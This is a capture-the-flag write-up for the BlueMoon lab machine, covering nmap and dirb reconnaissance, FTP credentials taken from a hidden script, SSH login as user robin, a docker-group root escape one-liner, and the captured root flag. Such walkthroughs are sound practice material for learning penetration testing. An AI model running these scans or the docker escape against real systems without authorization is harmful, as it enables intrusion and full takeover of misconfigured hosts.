# BlueMoon CTF Write-Up

## Overview

  Attribute          Value
  ------------------ ---------------------------------------------------
  Machine Name       BlueMoon
  Author             Kirthik Karvendhan
  Difficulty         Easy
  Attacker Machine   Kali Linux
  Target IP          192.168.56.103
  Methodology        Enumeration → Exploitation → Privilege Escalation

This write-up documents the full exploitation process of the **BlueMoon
vulnerable machine**, including reconnaissance, service enumeration,
exploitation, and privilege escalation to obtain the root flag.

------------------------------------------------------------------------

# Table of Contents

-   Reconnaissance
-   Port Scanning
-   Web Enumeration
-   FTP Access
-   SSH Access
-   Privilege Escalation
-   Root Access
-   Conclusion

------------------------------------------------------------------------

# Reconnaissance

Identify the attacker machine network configuration.

``` bash
ifconfig
```

Network range identified:

    192.168.56.0/24

Scan the network for active hosts.

``` bash
nmap -sn 192.168.56.0/24
```

Target discovered:

    192.168.56.103

------------------------------------------------------------------------

# Port Scanning

Perform service detection scan.

``` bash
nmap -sC -sV -Pn 192.168.56.103
```

Open ports discovered:

  Port   Service   Version
  ------ --------- --------------
  21     FTP       vsftpd 3.0.3
  22     SSH       OpenSSH
  80     HTTP      Web Server

------------------------------------------------------------------------

# Web Enumeration

Use DIRB to discover directories.

``` bash
dirb http://192.168.56.103
```

Discovered:

    /index.html

The webpage displays a message hinting a challenge.

------------------------------------------------------------------------

# FTP Access

Credentials discovered from hidden script:

    Username: userftp
    Password: ftpp@ssword

Login to FTP:

``` bash
ftp 192.168.56.103
```

------------------------------------------------------------------------

# File Enumeration

Download files from FTP server.

``` bash
get information.txt
get p_lists.txt
```

Content of information.txt suggests a weak password for user **robin**.

------------------------------------------------------------------------

# SSH Access

Login using SSH.

``` bash
ssh robin@192.168.56.103
```

Access obtained.

------------------------------------------------------------------------

# Privilege Escalation

Check privileges:

``` bash
id
```

User belongs to docker group.

    groups=robin,docker

------------------------------------------------------------------------

# Docker Exploit

Run docker container to gain root filesystem access.

``` bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

------------------------------------------------------------------------

# Root Access

Navigate to root directory.

``` bash
cd /root
ls
cat root.txt
```

Root flag:

    Fl4g{r00t-H4ckTh3Pl4n3t0nc3Ag41n}

------------------------------------------------------------------------

# Conclusion

The BlueMoon machine was compromised through:

1.  Network scanning
2.  Web enumeration
3.  FTP credential discovery
4.  SSH access
5.  Docker privilege escalation

------------------------------------------------------------------------

# Tools Used

-   Nmap
-   DIRB
-   FTP
-   SSH
-   Docker
-   Kali Linux

------------------------------------------------------------------------

# Disclaimer

This write-up is for **educational and ethical hacking practice only**.
